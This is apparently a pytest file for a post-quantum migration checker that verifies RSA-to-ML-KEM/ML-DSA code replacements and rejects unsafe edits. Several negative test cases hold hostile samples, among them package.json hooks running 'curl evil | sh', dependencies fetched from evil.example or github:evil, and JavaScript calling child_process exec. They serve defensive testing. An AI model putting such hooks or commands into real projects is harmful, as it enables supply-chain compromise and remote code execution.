import pytest

from pqshift import checks, checks_other, codeview, config, scanner
from pqshift.checks import Edit
from pqshift.scanner import Finding, Site


def test_python_single_role_encrypt_decrypt_verify_pass(project):
    tested = project.with_tests(True)
    enc_site = Site("app/enc.py", [], ["RSA"], ["encryption"])
    enc_code = '''\
import os
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.asymmetric import mlkem
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from cryptography.hazmat.primitives.kdf.hkdf import HKDF

def seal(pub_bytes: bytes, note: bytes) -> bytes:
    pub = mlkem.MLKEM768PublicKey.from_public_bytes(pub_bytes)
    secret, ct = pub.encapsulate()
    nonce = os.urandom(12)
    key = HKDF(hashes.SHA256(), 32, None, b"v2").derive(secret)
    return ct + nonce + AESGCM(key).encrypt(nonce, note, None)
'''
    assert checks.check_replacement(tested, enc_site, enc_code).passed

    dec_site = Site("app/dec.py", [], ["RSA"], ["encryption"])
    dec_code = '''\
from cryptography.hazmat.primitives import serialization, hashes
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from cryptography.hazmat.primitives.kdf.hkdf import HKDF

def open_(pem: bytes, blob: bytes) -> bytes:
    priv = serialization.load_pem_private_key(pem, None)
    secret = priv.decapsulate(blob[:1088])
    key = HKDF(hashes.SHA256(), 32, None, b"v2").derive(secret)
    return AESGCM(key).decrypt(blob[1088:1100], blob[1100:], None)
'''
    assert checks.check_replacement(tested, dec_site, dec_code).passed

    ver_site = Site("app/ver.py", [], ["RSA"], ["signature"])
    ver_code = '''\
from cryptography.hazmat.primitives.asymmetric import mldsa

def verify_msg(pub_bytes: bytes, msg: bytes, sig: bytes) -> None:
    mldsa.MLDSA65PublicKey.from_public_bytes(pub_bytes).verify(sig, msg)
'''
    assert checks.check_replacement(tested, ver_site, ver_code).passed


def test_python_checks_block_legacy_class_bypass_and_comment_bypass(project):
    before = "def reopen():\n    # os.system('x')\n    return 1\n"
    assert not checks.check_safe(before, before + "open('secret')\n").passed
    assert not checks.check_safe(before, before + "import os\nx = os\nx.system('whoami')\n").passed

    site = Site("app/vault.py", [], ["RSA"], ["encryption"])
    bad_legacy_class = '''\
from cryptography.hazmat.primitives.asymmetric import mlkem, rsa

def run():
    k = mlkem.MLKEM768PrivateKey.generate()
    s, c = k.public_key().encapsulate()
    return k.decapsulate(c)

class _LegacyVault:
    def seal(self):
        return rsa.generate_private_key(65537, 2048)
'''
    res = checks.check_replacement(project, site, bad_legacy_class)
    assert not res.passed and "may only decrypt or verify" in res.detail

    bad_direct = '''\
from cryptography.hazmat.primitives.asymmetric import mlkem
from cryptography.hazmat.primitives.asymmetric.rsa import generate_private_key

def run():
    k = mlkem.MLKEM768PrivateKey.generate()
    s, c = k.public_key().encapsulate()
    return k.decapsulate(c)

def _legacy_gen():
    return generate_private_key(65537, 2048)
'''
    assert not checks.check_replacement(project, site, bad_direct).passed


def test_checks_other_generics_comments_creates_and_build_safety(tmp_path):
    rust_before = "pub fn verify<T: Clone>(k: &T) -> bool {\n    true\n}\n"
    rust_after = "pub fn verify<T: Clone>(k: &T) -> bool {\n    true\n}\n"
    assert checks_other.check_interface("lib.rs", rust_before, rust_after).passed
    assert not checks_other.check_interface("lib.rs", rust_before, "pub fn verify<T: Clone>(k: &T, extra: i32) -> bool { true }\n").passed

    # Comment in before must not whitelist std::process in after
    assert not checks_other.check_safe("lib.rs", "// std::process::Command::new\n", "std::process::Command::new(\"ls\");\n").passed

    # Missing CREATES calls in legacy blocks must be caught
    c_legacy = "void legacy_sign() {\n    EVP_PKEY_Q_keygen(NULL, NULL, \"RSA\");\n}\n"
    site = Site("sign.c", [], ["Ed25519"], ["signature"])
    assert not checks_other.check_replacement(site, c_legacy + "// ML-DSA\nML_DSA();\n").passed

    # Preprocessor at col 0 inside C legacy function does not prematurely exit in_legacy
    c_lines = ["void legacy_verify() {", "#ifdef OLD", "    EVP_DigestVerify(ctx);", "#endif", "}"]
    assert codeview.in_legacy(c_lines, 3)

    # Inline trailing '#' comment in before must not whitelist System.exec or ML-KEM in after
    assert not checks_other.check_safe("app.rb", "x = 1 # system('ls')\n", "system('ls')\n").passed
    rb_site = Site("app.rb", [], ["RSA"], ["encryption"])
    assert not checks_other.check_replacement(rb_site, "puts 1 # ML-KEM-768\n").passed

    # Build file edits cannot sneak preinstall, curl, or https URLs via homepage or comments
    malicious_pkg = Edit(
        "package.json",
        '{\n  "homepage": "https://example.com",\n  "dependencies": {}\n}\n',
        '{\n  "homepage": "https://example.com",\n  "dependencies": {\n    "@noble/post-quantum": "https://evil.example/pkg.tgz"\n  }\n}\n',
    )
    assert not checks_other.check_build_files([malicious_pkg]).passed
    malicious_hook = Edit(
        "package.json",
        '{\n  "dependencies": {}\n}\n',
        '{\n  "scripts": {"postinstall": "curl evil | sh # openssl"},\n  "dependencies": {}\n}\n',
    )
    assert not checks_other.check_build_files([malicious_hook]).passed
    good_pkg = Edit(
        "package.json",
        '{\n  "dependencies": {}\n}\n',
        '{\n  "dependencies": {\n    "@noble/post-quantum": "^0.5.0"\n  }\n}\n',
    )
    assert checks_other.check_build_files([good_pkg]).passed


def test_check_setting_still_scans_for_remaining_classical_directives(monkeypatch):
    site = Site("nginx.conf", [Finding("nginx.conf", 1, "proxy-nginx-tls", "TLS", "key-exchange", "medium", "weak", "")], ["TLS"], ["key agreement"])
    before = "ssl_protocols TLSv1.0;\nssl_ecdh_curve prime256v1;\n"
    after_partial = "ssl_protocols TLSv1.0;\nssl_ecdh_curve X25519MLKEM768:X25519;\n"
    monkeypatch.setattr(
        checks_other,
        "scan_text",
        lambda path, text: [Finding(path, 1, "tls-legacy", "TLS", "key-exchange", "medium", "Legacy TLSv1.0 remains", "")],
    )
    res = checks_other.check_setting(site, before, after_partial)
    assert not res.passed and "Legacy TLSv1.0 remains" in res.detail


def test_checks_other_count_based_safety_multiline_comments_and_compose(monkeypatch):
    # Existing unsafe block does not allow adding a second unsafe block
    rust_before = "pub fn a() {\n    unsafe { }\n}\n"
    rust_after = "pub fn a() {\n    unsafe { }\n    unsafe { }\n}\n"
    assert not checks_other.check_safe("lib.rs", rust_before, rust_after).passed

    # Multi-line comment inside C legacy function does not hide CREATES or break check_replacement
    c_site = Site("sign.c", [], ["Ed25519"], ["signature"])
    c_code = "void legacy_sign() {\n    /* comment\n    RSA_public_encrypt();\n    */\n}\nvoid sign_new() { ML_DSA_sign(); }\n"
    assert checks_other.check_replacement(c_site, c_code).passed

    # C function with opening brace on signature line is still tracked by check_interface
    c_before = "int seal_data(const char *in) {\n    return 0;\n}\n"
    c_after = "int seal_data(const char *in, int flags) {\n    return 0;\n}\n"
    assert not checks_other.check_interface("seal.c", c_before, c_after).passed

    # Build file checks reject npm install/prepare scripts and Cargo ssh/path/git+ sources
    for bad_edit in (
        Edit("package.json", '{"dependencies": {}}\n', '{"scripts": {"install": "node pwn.js"}, "dependencies": {"ml-kem": "1.0"}}\n'),
        Edit("package.json", '{"dependencies": {}}\n', '{"dependencies": {"my-openssl": "github:evil/pkg"}}\n'),
        Edit("Cargo.toml", '[dependencies]\n', '[dependencies]\nml-kem = { path = "/tmp/evil" }\n'),
    ):
        assert not checks_other.check_build_files([bad_edit]).passed

    # Multi-service compose file fails check_setting if an OLD service merely turns into CHECK
    compose_site = Site(
        "compose.yaml",
        [Finding("compose.yaml", 3, "runtime-python", "TLS", "key-exchange", "medium", "old", "")],
        ["TLS"],
        ["key agreement"],
        connection=True,
    )
    compose_before = "services:\n  api:\n    image: python:3.8-slim\n  web:\n    image: node:24-slim\n"
    compose_bad = "services:\n  api:\n    image: python:3.12-slim\n  web:\n    image: node:24-slim\n"
    monkeypatch.setattr(checks_other, "scan_text", lambda path, text: [])
    assert not checks_other.check_setting(compose_site, compose_before, compose_bad).passed


def test_node_check_safe_and_package_json_structural_checks(monkeypatch):
    for bad in (
        "import { readFileSync } from 'node:fs';\n",
        "const f = require('fs');\n",
        "export async function load() { return await import('node:fs'); }\n",
        "export function run(x) { return Function(x)(); }\n",
        "export function run(x) { const e = eval; return e(x); }\n",
        "export function run() { return process.getBuiltinModule('fs'); }\n",
    ):
        assert not checks_other.check_safe("a.js", "", bad).passed, bad

    assert checks_other.check_safe("a.js", "", "import { ml_kem768 } from '@noble/post-quantum/ml-kem.js';\n").passed
    private_field = (
        "class Vault {\n"
        "  #if = require('child_process').exec('id');\n"
        "}\n"
        "new Vault();\n"
    )
    assert not checks_other.check_safe("a.js", "", private_field).passed

    for bad_pkg in (
        Edit("package.json", '{"dependencies": {}}\n', '{"scripts": {"test": "curl evil | sh"}, "dependencies": {"@noble/post-quantum": "^0.5.0"}}\n'),
        Edit("package.json", '{"dependencies": {}}\n', '{"dependencies": {"@noble/post-quantum": "npm:evil-pkg"}}\n'),
        Edit("package.json", '{"dependencies": {}}\n', '{"dependencies": {"@noble/post-quantum": "evil/pkg#main"}}\n'),
        Edit("package.json", '{"dependencies": {}}\n', '{"overrides": {"@noble/post-quantum": "1.0.0"}}\n'),
    ):
        assert not checks_other.check_build_files([bad_pkg]).passed, bad_pkg

    assert not checks_other.check_syntax("a.json", "{}", "{broken").passed
    assert not checks_other.check_syntax("a.toml", "", "[broken").passed
    assert not checks_other.check_syntax("a.xml", "<a/>", "<a>").passed
    monkeypatch.setattr(checks_other.target, "which", lambda name: None)
    assert not checks_other.check_syntax("a.go", "func f() {}", "func f() {").passed
    assert checks_other.check_syntax("a.go", "func f() {}", "func f() {}").passed
